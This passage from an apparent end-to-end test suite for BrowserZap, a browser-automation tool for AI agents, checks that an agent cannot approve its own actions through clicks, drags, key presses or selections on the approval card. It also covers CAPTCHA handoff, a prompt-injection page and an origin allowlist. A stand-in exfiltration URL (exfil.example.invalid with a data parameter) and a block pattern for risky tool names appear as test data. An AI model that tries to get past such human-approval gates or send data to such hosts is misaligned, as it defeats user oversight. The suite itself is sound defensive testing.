  const scrolled = await restingCardBox('form.html');
  await page('form.html', `window.scrollTo(0, 0); true`);
  await until(async () => Math.abs((await approvalCardBox('form.html')).top - atTop.top) < 1, { what: 'the card back at the top' });
  await until(async () => (await approvalCardBox('form.html')).pe === 'auto', { what: 'the card to take clicks' });

  // The agent names a press point where the scrolled card will land, then the page scrolls: the card is dead on arrival.
  const point = { x: (scrolled.left + scrolled.right) / 2, y: (scrolled.top + scrolled.bottom) / 2 };
  assert.equal((await engineOp('form.html', 'cursor', { phase: 'yield', points: [point] })).ok, true);
  assert.equal((await approvalCardBox('form.html')).pe, 'auto', 'the point is not on the card where it rests');
  await page('form.html', `window.scrollTo(0, ${step}); true`);
  const arrived = await until(async () => {
    const box = await approvalCardBox('form.html');
    return Math.abs(box.top - scrolled.top) < 1 ? box : null;
  }, { what: 'the card at the scrolled spot' });
  assert.equal(arrived.pe, 'none', 'the card moved onto the agent\'s press point does not take the press');

  // Many scrolls in one task: placement is coalesced per frame and still ends where the last scroll leaves the page.
  await page('form.html', `window.scrollTo(0, 0); true`);
  await until(async () => Math.abs((await approvalCardBox('form.html')).top - atTop.top) < 1, { what: 'the card back at the top' });
  await page('form.html', `for (let i = 0; i < 20; i++) window.scrollTo(0, ${step} + (i % 2)); window.scrollTo(0, ${step}); true`);
  await until(async () => Math.abs((await approvalCardBox('form.html')).top - scrolled.top) < 1, { what: 'the card at the final scroll spot' });
  await engineOp('form.html', 'approval', { phase: 'hide' });
  assert.equal(await approvalCardBox('form.html'), null);
  await page('form.html', `document.body.style.paddingTop = ''; document.body.style.paddingBottom = ''; window.scrollTo(0, 0); true`);
});

/** Every BUTTON of BrowserZap's overlays: `{ 'approve:Deny': { x, y, ... } }` (centre points, computed pointer-events). */
function overlayButtons(fragment) {
  return stack.overlays(fragment, async ({ tree, call: callNode }) => {
    const out = {};
    for (const [key, attr] of [['approve', 'data-browserzap-approve'], ['control', 'data-browserzap-control'], ['handoff', 'data-browserzap-handoff']]) {
      const host = findNode(tree, (n) => Object.hasOwn(n.attrs, attr));
      if (!host) continue;
      const buttons = [];
      const collect = (n) => { if (n.nodeName === 'BUTTON') buttons.push(n); n.children.forEach(collect); };
      collect(host);
      for (const b of buttons) {
        const info = await callNode(b.backendNodeId, `function () { const r = this.getBoundingClientRect();
          return { text: this.textContent.trim(), x: Math.round(r.left + r.width / 2), y: Math.round(r.top + r.height / 2), left: r.left, pe: getComputedStyle(this).pointerEvents }; }`);
        out[`${key}:${info.text}`] = info;
      }
    }
    return out;
  });
}

/** form.html with a pending approval card, and a page-wide transparent button under it that counts the clicks it gets. */
async function pendingCardWithBigTarget() {
  await go('form.html');
  await activate('form.html');
  const first = await call('element_click', { target: { name: 'Submit Registration' } });
  assert.equal(first.error?.code, 'USER_CONFIRMATION_REQUIRED');
  const buttons = await until(async () => {
    const found = await overlayButtons('form.html');
    return found['approve:Approve once'] ? found : null;
  }, { what: 'the on-page approval card' });
  await page('form.html', `(() => {
    window.__big = 0;
    const b = document.createElement('button'); b.id = 'big'; b.textContent = 'Big area';
    b.style.cssText = 'position:fixed;left:0;top:0;width:100vw;height:100vh;opacity:0.01;z-index:5;margin:0;padding:0;border:0';
    b.addEventListener('click', () => { window.__big += 1; });
    document.body.appendChild(b);
  })()`);
  return { first, buttons };
}
// The approval is still pending when the same call, with its id, still asks (the big target is taken away first: it covers the button).
const stillAsking = async (first) => {
  await page('form.html', `document.getElementById('big')?.remove()`);
  return (await call('element_click', { target: { name: 'Submit Registration' }, approvalId: first.approvalId })).error?.code === 'USER_CONFIRMATION_REQUIRED';
};

e2e('the agent\'s own click, drag and text selection that start on Approve reach the page and never the card', async () => {
  // element_click with an offset onto each of the card's buttons
  for (const label of ['approve:Approve once', 'approve:Deny', 'approve:Always allow on this site']) {
    const { first, buttons } = await pendingCardWithBigTarget();
    const point = buttons[label];
    assert.ok(point, `${label} is drawn`);
    const clicked = await call('element_click', { target: { name: 'Big area' }, offset: { x: point.x, y: point.y } });
    assert.equal(clicked.ok, true, clicked.summary);
    assert.equal(await page('form.html', 'window.__big'), 1, `the page got the click on ${label}`);
    assert.ok((await overlayButtons('form.html'))['approve:Approve once'], `${label}: the card is still up`);
    assert.equal(await stillAsking(first), true, `${label}: nothing was decided`);
  }

  // element_drag whose press is on Approve (and whose drop is on Deny)
  {
    const { first, buttons } = await pendingCardWithBigTarget();
    const a = buttons['approve:Approve once'];
    const d = buttons['approve:Deny'];
    await call('element_drag', { from: { name: 'Big area' }, fromOffset: { x: a.x, y: a.y }, by: { dx: d.x - a.x, dy: d.y - a.y } });
    assert.ok((await overlayButtons('form.html'))['approve:Approve once'], 'a drag from Approve to Deny left the card up');
    assert.equal(await stillAsking(first), true, 'a drag decided nothing');
  }

  // text_select whose first character is under Approve
  {
    const { first, buttons } = await pendingCardWithBigTarget();
    const a = buttons['approve:Approve once'];
    await page('form.html', `(() => {
      const e = document.createElement('div');
      e.setAttribute('contenteditable', 'true'); e.setAttribute('role', 'textbox'); e.setAttribute('aria-label', 'Probe editor');
      e.textContent = 'select this phrase';
      e.style.cssText = 'position:fixed;left:${Math.round(a.x - 30)}px;top:${Math.round(a.y - 8)}px;z-index:6;background:#fff;white-space:nowrap';
      document.body.appendChild(e);
    })()`);
    await call('text_select', { target: { name: 'Probe editor' }, text: 'select this phrase' });
    assert.ok((await overlayButtons('form.html'))['approve:Approve once'], 'a selection that starts on Approve left the card up');
    assert.equal(await stillAsking(first), true, 'a selection decided nothing');
  }
});

e2e('a press on the page that is released over Approve, Done or Stop activates none of them', async () => {
  const { first, buttons } = await pendingCardWithBigTarget();
  const a = buttons['approve:Approve once'];
  await stack.mouseEvents('form.html', [
    { type: 'mouseMoved', x: 5, y: 5 }, { type: 'mousePressed', x: 5, y: 5 },
    { type: 'mouseMoved', x: a.x, y: a.y }, { type: 'mouseReleased', x: a.x, y: a.y },
  ]);
  assert.equal(await stillAsking(first), true, 'a press elsewhere released over Approve decided nothing');
  const stop = buttons['control:Stop'] ?? (await overlayButtons('form.html'))['control:Stop'];
  if (stop) {
    await stack.mouseEvents('form.html', [
      { type: 'mouseMoved', x: 5, y: 5 }, { type: 'mousePressed', x: 5, y: 5 },
      { type: 'mouseMoved', x: stop.x, y: stop.y }, { type: 'mouseReleased', x: stop.x, y: stop.y },
    ]);
    assert.equal((await call('browser_status', {})).ok, true, 'the session is still the agent\'s');
  }
  const denied = (await overlayButtons('form.html'))['approve:Deny'];
  await stack.clickAt('form.html', denied.x, denied.y);
  await until(async () => !(await overlayButtons('form.html'))['approve:Approve once'], { what: 'the card to go after Deny' });

  await go('captcha.html');
  await activate('captcha.html');
  const pause = await call('task_pause', { message: 'Please look at this page.' });
  assert.equal(pause.state, 'needs_user');
  const done = await until(async () => (await overlayButtons('captcha.html'))['handoff:Done'], { what: 'Done' });
  await stack.mouseEvents('captcha.html', [
    { type: 'mouseMoved', x: 5, y: 5 }, { type: 'mousePressed', x: 5, y: 5 },
    { type: 'mouseMoved', x: done.x, y: done.y }, { type: 'mouseReleased', x: done.x, y: done.y },
  ]);
  assert.ok(await handoffOverlay('captcha.html'), 'a press elsewhere released over Done handed nothing back');
  await handBackInPanel();
  assert.equal((await call('task_resume', { waitMs: 5000 })).ok, true);
});

e2e('after a screenshot hides and restores the overlays, the card is still shown (display stays block !important)', async () => {
  await go('form.html');
  await activate('form.html');
  const first = await call('element_click', { target: { name: 'Submit Registration' } });
  assert.equal(first.error?.code, 'USER_CONFIRMATION_REQUIRED');
  await until(() => approvalCard('form.html'), { what: 'the on-page approval card' });
  // A page rule that tries to hide every div: only the host's inline display:block !important keeps the card up.
  await page('form.html', `(() => { const s = document.createElement('style'); s.id = 'hide-divs'; s.textContent = 'div { display: none }'; document.head.appendChild(s); })()`);
  const shown = () => page('form.html', `getComputedStyle(document.querySelector('[data-browserzap-approve]')).display`);
  assert.equal(await shown(), 'block');
  await engineOp('form.html', 'approval', { phase: 'suppress' });
  assert.equal(await shown(), 'none');
  await engineOp('form.html', 'approval', { phase: 'restore' });
  assert.equal(await shown(), 'block', 'restore brings it back with display:block !important, so the page rule cannot hide it');
  await page('form.html', `document.getElementById('hide-divs').remove()`);
  // The page reflowed twice: press Deny where the card has settled, not where it was a moment ago.
  let lastSeen;
  const denied = await until(async () => {
    const seen = await approvalCard('form.html');
    const same = JSON.stringify(seen?.deny) === lastSeen;
    lastSeen = JSON.stringify(seen?.deny);
    return same ? seen : null;
  }, { interval: 300, what: 'the card to settle' });
  await stack.clickAt('form.html', denied.deny.x, denied.deny.y);
  await until(async () => (await approvalCard('form.html')) === null, { what: 'the card to go after Deny' });
});

e2e('Space, Shift+Space, text with spaces and Enter on a custom button ask when a click would; typing in fields never does', async () => {
  await go('key-activation.html');
  await activate('key-activation.html');
  const focus = (id) => page('key-activation.html', `document.getElementById(${JSON.stringify(id)}).focus(), document.activeElement.id`);
  const pressed = async () => JSON.parse(await page('key-activation.html', 'JSON.stringify(window.__pressed)'));

  await focus('delete-account');
  const space = await call('browser_press_key', { key: 'Space' });
  assert.equal(space.error?.code, 'USER_CONFIRMATION_REQUIRED', 'Space presses a "Delete account" button');
  const shift = await call('browser_press_key', { key: 'Space', modifiers: ['shift'] });
  assert.equal(shift.error?.code, 'USER_CONFIRMATION_REQUIRED', 'Shift+Space too');
  const typed = await call('browser_press_key', { text: 'two words' });
  assert.equal(typed.error?.code, 'INVALID_ARGUMENT', 'a space in typed text is a press of the focused button');
  assert.deepEqual(await pressed(), [], 'none of them pressed it');

  await focus('delete-everything');
  assert.equal((await call('browser_press_key', { key: 'Enter' })).error?.code, 'USER_CONFIRMATION_REQUIRED', 'Enter on a role=button element');
  assert.equal((await call('browser_press_key', { key: 'Space' })).error?.code, 'USER_CONFIRMATION_REQUIRED', 'Space on a role=button element');

  await focus('remove-all');
  assert.equal((await call('browser_press_key', { key: 'Space' })).error?.code, 'USER_CONFIRMATION_REQUIRED', 'Space on a "Permanently delete my account" checkbox');
  assert.deepEqual(await pressed(), []);

  // A focus stop that is not a control: a scroll region and a role=application board take Space, Enter and spaced text as before.
  for (const id of ['scroller', 'game']) {
    await focus(id);
    for (const args of [{ key: 'Space' }, { key: 'Space', modifiers: ['shift'] }, { key: 'Enter' }, { text: 'move left' }]) {
      const free = await call('browser_press_key', args);
      assert.equal(free.ok, true, `${id} ${JSON.stringify(args)}: ${free.summary}`);
    }
  }
  // A custom div that is clickable (pointer cursor, click handler) and named Pay asks, as a click on it would.
  await focus('pay-div');
  assert.equal((await call('browser_press_key', { key: 'Space' })).error?.code, 'USER_CONFIRMATION_REQUIRED', 'Space on a custom Pay div');
  assert.equal((await call('browser_press_key', { key: 'Enter' })).error?.code, 'USER_CONFIRMATION_REQUIRED', 'Enter on a custom Pay div');
  assert.equal((await call('browser_press_key', { text: 'two words' })).error?.code, 'INVALID_ARGUMENT', 'typed spaces would press it');
  assert.deepEqual(await pressed(), []);

  // A focusable label with no role, handler or pointer cursor of its own (the page listens higher up) asks too.
  await focus('delegated');
  for (const key of ['Space', 'Enter']) {
    assert.equal((await call('browser_press_key', { key })).error?.code, 'USER_CONFIRMATION_REQUIRED', `${key} on a delegated "Delete my account"`);
  }

  // The same control a click would not ask about is not asked about for a key either.
  await focus('save-draft');
  const safe = await call('browser_press_key', { key: 'Space' });
  assert.equal(safe.ok, true, safe.summary);
  assert.deepEqual(await pressed(), ['save-draft']);

  // Spaces in a text field, a text area and an editor are typing: no approval, and the text arrives.
  for (const id of ['note', 'notes', 'editor']) {
    await focus(id);
    const typedText = await call('browser_press_key', { text: 'two words' });
    assert.equal(typedText.ok, true, `${id}: ${typedText.summary}`);
    const key = await call('browser_press_key', { key: 'Space' });
    assert.equal(key.ok, true, `${id}: ${key.summary}`);
    assert.match(await page('key-activation.html', `document.getElementById(${JSON.stringify(id)}).value ?? document.getElementById(${JSON.stringify(id)}).textContent`), /^two words\s$/, id);
  }
});

e2e('a key approved for one control is not pressed when the focus moves to another while the approval is held', async () => {
  await go('key-activation.html');
  await activate('key-activation.html');
  const pressed = async () => JSON.parse(await page('key-activation.html', 'JSON.stringify(window.__pressed)'));
  await page('key-activation.html', `document.getElementById('delete-account').focus()`);
  const ask = await call('browser_press_key', { key: 'Space' });
  assert.equal(ask.error?.code, 'USER_CONFIRMATION_REQUIRED');
  const card = await until(() => approvalCard('key-activation.html'), { what: 'the on-page approval card' });
  assert.match(card.text, /presses button "Delete account"/);

  // The repeated call waits for the decision (up to APPROVAL_HOLD_MS). The focus moves while it waits, then the person approves.
  const held = call('browser_press_key', { key: 'Space', approvalId: ask.approvalId });
  await sleep(500);
  await page('key-activation.html', `document.getElementById('save-draft').focus()`);
  await stack.clickAt('key-activation.html', card.approve.x, card.approve.y);
  const moved = await held;
  assert.equal(moved.error?.code, 'STALE_SNAPSHOT', moved.summary);
  assert.deepEqual(await pressed(), [], 'the approved key was pressed on no control');
});

e2e('field_fill on a consequential checkbox asks like a click; an already-correct state is a no-op with no prompt', async () => {
  await go('key-activation.html');
  await activate('key-activation.html');
  const checked = () => page('key-activation.html', `document.getElementById('remove-all').checked`);

  // Already as asked (unchecked): nothing is clicked, so nothing asks.
  const noop = await call('field_fill', { target: { label: 'Permanently delete my account' }, value: 'false' });
  assert.equal(noop.ok, true, noop.summary);
  assert.equal(noop.evidence.changed, false);

  const ask = await call('field_fill', { target: { label: 'Permanently delete my account' }, value: 'true' });
  assert.equal(ask.error?.code, 'USER_CONFIRMATION_REQUIRED', 'checking it is a click on a "Permanently delete my account" control');
  assert.ok(ask.approvalId);
  assert.equal(await checked(), false, 'not checked before the person approves');
  const card = await until(() => approvalCard('key-activation.html'), { what: 'the on-page approval card' });
  assert.match(card.text, /Check .*Permanently delete my account/);
  await stack.clickAt('key-activation.html', card.approve.x, card.approve.y);
  await until(async () => (await approvalCard('key-activation.html')) === null, { what: 'the card to go after the decision' });
  const done = await call('field_fill', { target: { label: 'Permanently delete my account' }, value: 'true', approvalId: ask.approvalId });
  assert.equal(done.ok, true, done.summary);
  assert.equal(await checked(), true);

  // The approval was single use: unchecking it asks again.
  const again = await call('field_fill', { target: { label: 'Permanently delete my account' }, value: 'false', approvalId: ask.approvalId });
  assert.equal(again.error?.code, 'USER_CONFIRMATION_REQUIRED');
  assert.equal(await checked(), true);

  // form_fill reaches the same rule, and says how to continue.
  const form = await call('form_fill', { fields: [{ target: { label: 'Note' }, value: 'x' }, { target: { label: 'Permanently delete my account' }, value: 'false' }] });
  assert.equal(form.ok, false);
  assert.match(form.nextAction ?? '', /approvalId/);
});

e2e('the approval card never covers nearby form fields (B-01)', async () => {
  await go('approval-space.html');
  await activate('approval-space.html');
  // The button sits at the bottom of a page that cannot scroll, with two inputs
  // directly above it: "above" has room, but only over those fields.
  const ask = await call('element_click', { target: { name: 'Submit delivery time' } });
  assert.equal(ask.error?.code, 'USER_CONFIRMATION_REQUIRED');
  const card = await until(() => approvalCard('approval-space.html'), { what: 'the on-page approval card' });
  assert.ok(card.rect, 'the card was drawn');

  const controls = JSON.parse(await page('approval-space.html', `JSON.stringify(
    [...document.querySelectorAll('input, button')].map((el) => {
      const r = el.getBoundingClientRect();
      return { what: el.id || el.tagName, left: r.left, top: r.top, right: r.right, bottom: r.bottom, width: r.width, height: r.height };
    }).filter((r) => r.width > 0 && r.height > 0))`));
  assert.ok(controls.length >= 3, 'the fixture has two fields and a button');
  for (const c of controls) {
    const overlaps = card.rect.left < c.right && card.rect.right > c.left
      && card.rect.top < c.bottom && card.rect.bottom > c.top;
    assert.equal(overlaps, false, `the card must not cover ${c.what}: card ${JSON.stringify(card.rect)}`);
  }
  // It stays next to what it asks about: on the button's row (beside it), not up among the fields.
  const submit = controls.find((c) => c.what === 'submit-delivery');
  assert.ok(card.rect.top <= submit.bottom && card.rect.bottom >= submit.top, `the card is on the button's row: ${JSON.stringify(card.rect)}`);

  await stack.clickAt('approval-space.html', card.deny.x, card.deny.y);
  await until(async () => (await approvalCard('approval-space.html')) === null, { what: 'the card to go after Deny' });
});

e2e('key presses reach a background tab: listeners fire and Tab moves focus', async () => {
  await go('labels.html');
  await stack.background('labels.html');
  await page('labels.html', `window.__keys = []; addEventListener('keydown', (e) => __keys.push(e.key), true); true`);
  const fill = await call('field_fill', { target: { label: 'Home phone' }, value: '1' });
  assert.equal(fill.ok, true, fill.summary);
  const esc = await call('browser_press_key', { key: 'Escape' });
  assert.equal(esc.ok, true);
  assert.equal(esc.evidence.input, 'trusted');
  const tab = await call('browser_press_key', { key: 'Tab' });
  assert.equal(tab.ok, true, tab.summary);
  // Typing is key events too: the fill's "1" reaches the page's keydown
  // listener, then Escape and Tab (F-1).
  assert.deepEqual(JSON.parse(await page('labels.html', 'JSON.stringify(__keys)')), ['1', 'Escape', 'Tab'],
    'the page itself received the typed key and both key presses');
  assert.equal(await page('labels.html', 'document.activeElement.id'), 'phone-work', 'focus moved to the next field');
});

// ─── Dynamic pages and stale references ─────────────────────────────────────

e2e('late field: wait_for_state instead of a sleep, then fill', async () => {
  await go('dynamic.html');
  const waited = await call('wait_for_state', { target: { label: 'Late city' }, timeoutMs: 5000 });
  assert.equal(waited.ok, true, waited.summary);
  const fill = await call('field_fill', { target: { label: 'Late city' }, value: 'Lisbon' });
  assert.equal(fill.ok, true, fill.summary);
  assert.equal(await page('dynamic.html', `document.getElementById('late-city').value`), 'Lisbon');
});

e2e('a ref survives attribute churn on the same element (the mutated control)', async () => {
  await go('dynamic.html');
  const snap = await call('page_inspect', { includeText: false });
  const ref = snap.snapshot.elements.find((e) => e.name === 'Run Mutation Check').ref;
  // The fixture rewrites id/data-* at 1500 ms page time, but Chrome throttles
  // timers in a hidden tab. Wait for the mutation itself rather than a fixed
  // sleep; this test is about the ref surviving it, not about wall-clock time.
  await until(() => stack.pageEval('dynamic.html', `!!document.getElementById('mutating-action-v2')`), {
    timeout: 10000, what: 'the fixture control to mutate',
  });
  const click = await call('element_click', { target: { ref }, expect: { text: 'current id="mutating-action-v2"' } });
  assert.equal(click.ok, true, click.summary);
  assert.match(await page('dynamic.html', `document.getElementById('dynamic-log').textContent`), /current id="mutating-action-v2"/);
});

e2e('a ref from a previous page is rejected as stale, never retargeted blindly', async () => {
  await go('ambiguous.html');
  const snap = await call('page_inspect', { includeText: false });
  const cancelRef = snap.snapshot.elements.find((e) => e.name === 'Cancel').ref;
  await go('ambiguous.html'); // reload: new document, all refs gone
  const stale = await call('element_click', { target: { ref: cancelRef } });
  assert.equal(stale.ok, false);
  assert.equal(stale.error.code, 'STALE_SNAPSHOT');
  assert.equal(await page('ambiguous.html', `document.getElementById('click-log').textContent`), '');
});

e2e('hidden, disabled and shadow-DOM controls: refuse what cannot be used, reach what can', async () => {
  await go('unsupported.html');
  const hidden = await call('element_click', { target: { name: 'Submit hidden order code' } });
  assert.equal(hidden.error?.code, 'TARGET_NOT_INTERACTABLE');
  const disabled = await call('element_click', { target: { name: 'Submit Disabled Action' } });
  assert.equal(disabled.error?.code, 'TARGET_NOT_INTERACTABLE');
  assert.match(await page('unsupported.html', `document.getElementById('disabled-log').textContent`), /empty/);

  const shadow = await call('element_click', { target: { name: 'Shadow Save' }, expect: { text: 'button clicked' } });
  assert.equal(shadow.ok, true, shadow.summary);
  assert.match(await page('unsupported.html', `document.getElementById('shadow-log').textContent`), /button clicked/);
});

e2e('oversized pages produce a bounded snapshot', async () => {
  await go('index.html');
  const snap = await call('page_inspect', { maxElements: 10, maxTextChars: 500 });
  assert.equal(snap.ok, true);
  assert.equal(snap.snapshot.elements.length, 10);
  assert.ok(snap.snapshot.counts.visible > 10);
  assert.equal(snap.snapshot.limits.truncated, true);
  assert.ok(snap.snapshot.text.length <= 500);
  assert.ok(JSON.stringify(snap).length < 64 * 1024);
});

// ─── Redirects and origin policy ─────────────────────────────────────────────

e2e('cross-origin redirect is reported as such', async () => {
  const result = await call('browser_navigate', { url: `${base}/redirect.html?to=${encodeURIComponent(`${altBase}/scoped.html`)}` });
  assert.equal(result.ok, true, result.summary);
  assert.equal(result.evidence.crossOrigin, true);
  assert.equal(new URL(result.evidence.finalUrl).origin, altBase);
  assert.match(result.summary, /different origin/);
});

e2e('with an origin allowlist, a redirect off the allowlist is blocked and further actions refused', async () => {
  const restricted = startMcp({ home: stack.home, port: stack.bridgePort, env: { BROWSERZAP_ALLOWED_ORIGINS: base } });
  try {
    await until(() => restricted.stderr().includes('session_registered'), { what: 'restricted MCP session' });
    const ok = await restricted.call('browser_navigate', { url: `${base}/index.html` });
    assert.equal(ok.ok, true, ok.summary);
    const redirected = await restricted.call('browser_navigate', { url: `${base}/redirect.html?to=${encodeURIComponent(`${altBase}/scoped.html`)}` });
    assert.equal(redirected.error?.code, 'POLICY_BLOCKED');
    const after = await restricted.call('page_inspect', {});
    assert.equal(after.error?.code, 'POLICY_BLOCKED', 'no actions on the off-list origin');
    const exfil = await restricted.call('browser_navigate', { url: 'https://exfil.example.invalid/collect?data=x' });
    assert.equal(exfil.error?.code, 'POLICY_BLOCKED');
  } finally {
    await restricted.stop();
  }
});

// ─── Submit timeout without blind retry ──────────────────────────────────────

e2e('slow submit: a missed postcondition says "do not click again" and the order is placed once', async () => {
  await fetch(`${base}/__count/reset`, { method: 'POST' });
  await go('slow-submit.html');
  const ask = await call('element_click', { target: { name: 'Submit Order' } });
  assert.equal(ask.error?.code, 'USER_CONFIRMATION_REQUIRED');
  assert.equal(ask.risk, 'financial');
  await approveInPanel(ask.approvalId);
  const click = await call('element_click', {
    target: { name: 'Submit Order' },
    approvalId: ask.approvalId,
    expect: { urlContains: 'submit-result.html' },
    timeoutMs: 2000,
  });
  assert.equal(click.ok, false);
  assert.equal(click.error.code, 'POSTCONDITION_NOT_MET');
  assert.match(click.nextAction, /Do NOT click again/);

  const settled = await call('wait_for_state', { urlContains: 'submit-result.html', timeoutMs: 10000 });
  assert.equal(settled.ok, true, settled.summary);
  const { count } = await (await fetch(`${base}/__count`)).json();
  assert.equal(count, 1, 'exactly one submission');
});

// ─── Verification pages and human handoff ────────────────────────────────────

e2e('CAPTCHA page: actions stop, the user takes over, and BrowserZap resumes after re-checking', async () => {
  await go('captcha.html');
  const snap = await call('page_inspect', { includeText: false });
  assert.equal(snap.snapshot.challenge?.kind, 'captcha');

  const claim = await call('element_click', { target: { name: 'I have completed verification' } });
  assert.equal(claim.error?.code, 'USER_ACTION_REQUIRED', 'automation must not press the human-only button');
  assert.match(await page('captcha.html', `document.getElementById('verify-status').textContent`), /not confirmed/);

  const pause = await call('task_pause', { message: 'Please complete the verification on this page.' });
  assert.equal(pause.state, 'needs_user');
  const blocked = await call('page_inspect', {});
  assert.equal(blocked.error?.code, 'USER_ACTION_REQUIRED', 'the agent is locked out while the user has control');

  const waiting = await call('task_resume', { waitMs: 300 });
  assert.equal(waiting.state, 'needs_user');

  // The "human" verifies, then hands back from the side panel.
  await page('captcha.html', `document.getElementById('verify-human-button').click()`);
  await handBackInPanel('verified');
  const resumed = await call('task_resume', { waitMs: 5000 });
  assert.equal(resumed.ok, true, resumed.summary);
  assert.match(resumed.summary, /verified/);
  assert.match(resumed.nextAction, /page_inspect/);

  const proceed = await call('element_click', { target: { name: 'Continue' }, expect: { text: 'handoff evidence' } });
  assert.equal(proceed.ok, true, proceed.summary);
  assert.equal(await page('captcha.html', `document.getElementById('handoff-evidence').hidden`), false);
});

// ─── Prompt injection ────────────────────────────────────────────────────────

e2e('prompt-injection page: content is labelled untrusted and nothing is followed or fetched', async () => {
  await go('injection.html');
  const snap = await call('page_inspect', {});
  assert.equal(snap.ok, true);
  assert.match(snap.snapshot.contentTrust, /untrusted/);
  assert.equal(await page('injection.html', `location.pathname`), '/injection.html', 'no navigation happened');
  // Nothing in the tool surface can read env vars, files or send mail; the
  // only outbound path is navigation, covered by the allowlist test above.
  const tools = (await mcp.request('tools/list', {})).result.tools.map((t) => t.name);
  // Whole words of a tool name: "browser_select_profile" is not a file tool.
  // file_upload is the one deliberate exception: every file needs the person's
  // approval naming it, and secret-looking files are refused even then
  // (tests/e2e/upload.e2e.mjs). A new file/exec/network tool must fail here.
  const risky = tools.filter((n) => n !== 'file_upload' && n.split('_').some((w) => /^(exec|eval|file|files|env|mail|fetch|http|https)$/i.test(w)));
  assert.deepEqual(risky, []);
});

// ─── Screenshots, tabs, isolation ────────────────────────────────────────────

e2e('screenshot is on demand, JPEG, saved locally', async () => {
  await go('about.html');
  const shot = await call('screenshot_capture', {});
  assert.equal(shot.ok, true, shot.summary);
  assert.equal(shot._content[0].type, 'image');
  assert.ok(fs.statSync(shot.screenshotPath).size > 1000);
});

e2e('two clients: each session is confined to its own tabs', async () => {
  const other = startMcp({ home: stack.home, port: stack.bridgePort });
  try {
    await until(() => other.stderr().includes('session_registered'), { what: 'second MCP session' });
    await go('about.html');
    const mine = await call('browser_list_tabs', {});
    const myTab = mine.tabs.find((t) => t.active).id;
    const steal = await other.call('browser_switch_tab', { tabId: myTab });
    assert.equal(steal.ok, false);
    assert.equal(steal.error.code, 'PERMISSION_REQUIRED');
    const theirs = await other.call('browser_navigate', { url: `${base}/index.html` });
    assert.equal(theirs.ok, true);
    assert.equal(await page('about.html', `location.pathname`), '/about.html', 'my tab was not touched');
  } finally {
    await other.stop();
  }
});

e2e('wait_for_state times out cleanly instead of polling forever', async () => {
  await go('about.html');
  const started = Date.now();
  const result = await call('wait_for_state', { text: 'this text never appears', timeoutMs: 800 });
  assert.equal(result.error?.code, 'TIMEOUT');
  assert.ok(Date.now() - started < 4000);
});

// ─── Synthetic cursor ────────────────────────────────────────────────────────

e2e('a visible-tab click draws the synthetic cursor and keeps it parked', async () => {
  await go('ambiguous.html');
  const tabs = await call('browser_list_tabs', {});
  const sessionTab = tabs.tabs.find((tab) => tab.url.includes('ambiguous.html'));
  assert.ok(sessionTab, 'the session tab is listed');
  const switched = await call('browser_switch_tab', { tabId: sessionTab.id });
  assert.equal(switched.ok, true, switched.summary);
  await until(() => stack.tabActive('ambiguous.html'), { what: 'active fixture tab' });

  // Watch the host element, not the closed shadow root: only the host is
  // observable from the page. It stays parked after the click; the session's end clears it.
  await page('ambiguous.html', `(() => {
    window.__bzCursor = { added: 0, removed: 0 };
    const isHost = (node) => node && node.nodeType === 1 && node.hasAttribute && node.hasAttribute('data-browserzap-cursor');
    new MutationObserver((records) => {
      for (const record of records) {
        for (const node of record.addedNodes) if (isHost(node)) window.__bzCursor.added += 1;
        for (const node of record.removedNodes) if (isHost(node)) window.__bzCursor.removed += 1;
      }
    }).observe(document.documentElement, { childList: true });
    return true;
  })()`);

  const clicked = await call('element_click', {
    target: { name: 'Continue', within: 'Billing account' },
    expect: { text: 'Billing account -> Continue' },
  });
  assert.equal(clicked.ok, true, clicked.summary);
  assert.equal(clicked.evidence.clickVia, 'trusted', 'the active tab uses trusted input');
  assert.ok(await page('ambiguous.html', `window.__bzCursor.added`) >= 1, 'the cursor overlay was drawn');
  await sleep(1200);
  assert.equal(await page('ambiguous.html', `window.__bzCursor.removed`), 0, 'the cursor stays parked after the click');

  // A button with no listener: the cursor is drawn, but the page does not
  // change. The overlay's own DOM insertion must not be counted as a change.
  const logBefore = await page('ambiguous.html', `document.getElementById('click-log').textContent`);
  await page('ambiguous.html', `(() => {
    const old = document.getElementById('billing-continue');
    old.replaceWith(old.cloneNode(true));
    window.__bzCursor.added = 0;
    window.__bzCursor.removed = 0;
  })()`);
  const noop = await call('element_click', { target: { name: 'Continue', within: 'Billing account' } });
  assert.equal(noop.ok, true, noop.summary);
  assert.equal(noop.evidence.noObservableChange, true, 'the cursor itself is not a page change');
  assert.match(noop.summary, /no page change was observed/, 'a plain no-effect click keeps its wording (V4-3 scope)');
  assert.ok(await page('ambiguous.html', `!!document.querySelector('[data-browserzap-cursor]')`), 'the cursor is on the page for the no-op click');
  assert.equal(await page('ambiguous.html', `document.getElementById('click-log').textContent`), logBefore, 'the no-op click logged nothing');
});

// ─── Control feedback: labels, the indicator, Stop ──────────────────────────

e2e('field_fill names the field beside it (no arrow while typing) and never draws the value', async () => {
  await go('form.html');
  await activate('form.html');
  const marker = 'LabelMarker-4417';
  const filled = await call('field_fill', { target: { label: 'Full name' }, value: marker });
  assert.equal(filled.ok, true, filled.summary);

  const label = await until(async () => {
    const text = await overlayText('form.html', 'data-browserzap-cursor');
    return text === 'type · Full name' ? text : null;
  }, { timeout: 3000, what: 'the fill label on the page' });
  assert.equal(label, 'type · Full name', 'the label names the field');
  assert.equal(label.includes(marker), false, 'the typed value is never drawn');
  assert.equal(await page('form.html', `document.getElementById('full-name').value`), marker);

  const selected = await call('select_option', { target: { label: 'Plan' }, option: { label: 'Team' } });
  assert.equal(selected.ok, true, selected.summary);
  assert.equal(await until(async () => {
    const text = await overlayText('form.html', 'data-browserzap-cursor');
    return text === 'select · Plan' ? text : null;
  }, { timeout: 3000, what: 'the select label on the page' }), 'select · Plan');
});

e2e('a sensitive target is named only by its verb', async () => {
  await go('form.html');
  await activate('form.html');
  // A password field is a reversible click, so the cursor is drawn for it.
  const pending = call('element_click', { target: { label: 'Password' } });
  const label = await until(() => overlayText('form.html', 'data-browserzap-cursor'), {
    timeout: 3000, what: 'the click label',
  });
  assert.equal(label, 'click', 'a sensitive target gets no name');
  assert.equal(/password|pwd/i.test(label), false);
  const clicked = await pending;
  assert.equal(clicked.ok, true, clicked.summary);
});

e2e('a trusted key press glides the cursor to the focused control and labels it', async () => {
  await go('form.html');
  await activate('form.html');
  const filled = await call('field_fill', { target: { label: 'Full name' }, value: 'Key Test' });
  assert.equal(filled.ok, true, filled.summary);
  // The label is up for under a second, so read it while the press is running.
  const pressing = call('browser_press_key', { key: 'Escape' });
  const label = await until(async () => {
    const text = await overlayText('form.html', 'data-browserzap-cursor');
    return text === 'press Escape' ? text : null;
